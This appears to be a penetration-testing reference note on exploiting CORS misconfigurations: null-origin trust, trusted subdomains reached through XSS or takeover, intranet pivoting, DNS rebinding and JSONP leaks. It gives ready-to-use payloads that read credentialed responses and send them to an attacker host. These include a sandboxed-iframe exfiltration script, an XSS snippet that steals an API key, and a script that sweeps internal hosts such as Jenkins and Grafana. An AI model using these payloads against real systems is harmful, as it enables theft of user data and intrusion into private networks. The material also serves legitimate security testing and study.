# Trusted null origin, subdomain trust, and the intranet pivot

## Trusted null origin
`ACAO: null` is a valid value some apps whitelist (usually for local dev). Browsers send
`Origin: null` from: cross-origin redirects, `data:`/`file:` documents, serialized data, and
**sandboxed iframes**. Any site can therefore forge `null`:
```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="
  <script>
    fetch('https://target/api/user/profile', {credentials:'include'})
      .then(r => r.text())
      .then(d => new Image().src = 'https://attacker/collect?data=' + encodeURIComponent(d));
  </script>">
</iframe>
```
(`data:text/html,<script>...</script>` as `src` also works.) If the server returns `ACAO: null` +
`ACAC: true`, the sandboxed request reads the credentialed response. Kettle stole encrypted wallet
backups this way. **null is more dangerous than `*`** because the wildcard+credentials ban does NOT
apply to `null`.

## Trust-all-subdomains (`*.target.com`)
If the server reflects/trusts any `*.target.com` origin with `ACAC: true`, the main app's secrets are
only as safe as the WEAKEST subdomain. Two ways to weaponize:

### a) XSS on a trusted subdomain
Find a reflected/stored XSS on any trusted subdomain and host the credentialed read there:
```
https://sub.target.com/?q=<script>
 fetch('https://target.com/api/requestApiKey',{credentials:'include'})
   .then(r=>r.text()).then(d=>location='https://attacker/log?k='+encodeURIComponent(d));
</script>
```
The request's Origin is `https://sub.target.com` (trusted), so the read succeeds. (PortSwigger
"Exploiting XSS via CORS trust"; Hostinger #3081691 is this shape in the wild: a trusted,
third-party-hosted subdomain with HTML injection -> steal the auth token -> mint a JWT -> ATO.)

### b) Subdomain takeover
Enumerate subdomains for dangling DNS (`dig +short CNAME abandoned.target.com`) pointing to an
unclaimed S3/Heroku/Azure/etc. Claim it -> you control a `*.target.com` origin -> host the read
there. No XSS needed; the origin itself is now attacker-controlled and trusted.

### Why third-party subdomains are the classic weak link
Companies point subdomains at third-party apps with unknown security. "Trust all subdomains, even
future/non-existent ones" means one XSS or one takeover anywhere under the apex breaks the main app.
Enumerate ALL subdomains, including those that appear only in the CORS/redirect/postMessage allowlists.

## Intranet / internal pivot (works WITHOUT credentials)
Most CORS attacks need `ACAC: true`. The exception: when **network location is the authentication**
(internal apps that trust requests just because they come from inside). If an internal endpoint
returns `ACAO: *` (even without credentials), a page the victim-in-the-network visits can read it via
their browser:
```html
<script>
 ['http://192.168.0.1/','http://jenkins.internal:8080/api/','http://grafana.internal:3000/']
  .forEach(h => fetch(h,{credentials:'include'})
     .then(r=>r.text()).then(d=>fetch('https://attacker/collect',{method:'POST',body:h+'::'+d}))
     .catch(()=>{}));
</script>
```
Victim's browser becomes a proxy into the private network (similar impact to DNS rebinding, simpler).

### Private Network Access (PNA)
Modern browsers add `Access-Control-Request-Private-Network: true` to the preflight when a public page
targets a private host; the internal server must answer `Access-Control-Allow-Private-Network: true`.
Enforcement has been repeatedly paused, so test both the spec flow and the lax behavior. Notes:
`0.0.0.0` reaches localhost on Linux/Mac and is sometimes not treated as "local"; a local endpoint's
PUBLIC IP may still be served if sourced from the LAN.

### DNS rebinding (SOP bypass when network-location is the trust)
Point an attacker hostname at your IP (serve the payload), then re-point it to `127.0.0.1`/`0.0.0.0`/
an internal IP (or CNAME to an internal name): first-then-second, multiple-A fast rebind (blackhole
the first IP), or DNS-cache flooding via a service worker. Works over DoH. Tools: Singularity of
Origin, DNSrebinder, rebind.it. Cross-ref the `ssrf` skill.

## XSSI / JSONP shortcut
SOP doesn't cover `<script src>`. If the secret endpoint has a `callback=`/JSONP mode, request it with
a callback -> the server returns `Content-Type: application/javascript` and the data is readable via a
`<script>` include, sidestepping CORS entirely. Dynamic cookie-authed JS has the same exposure.
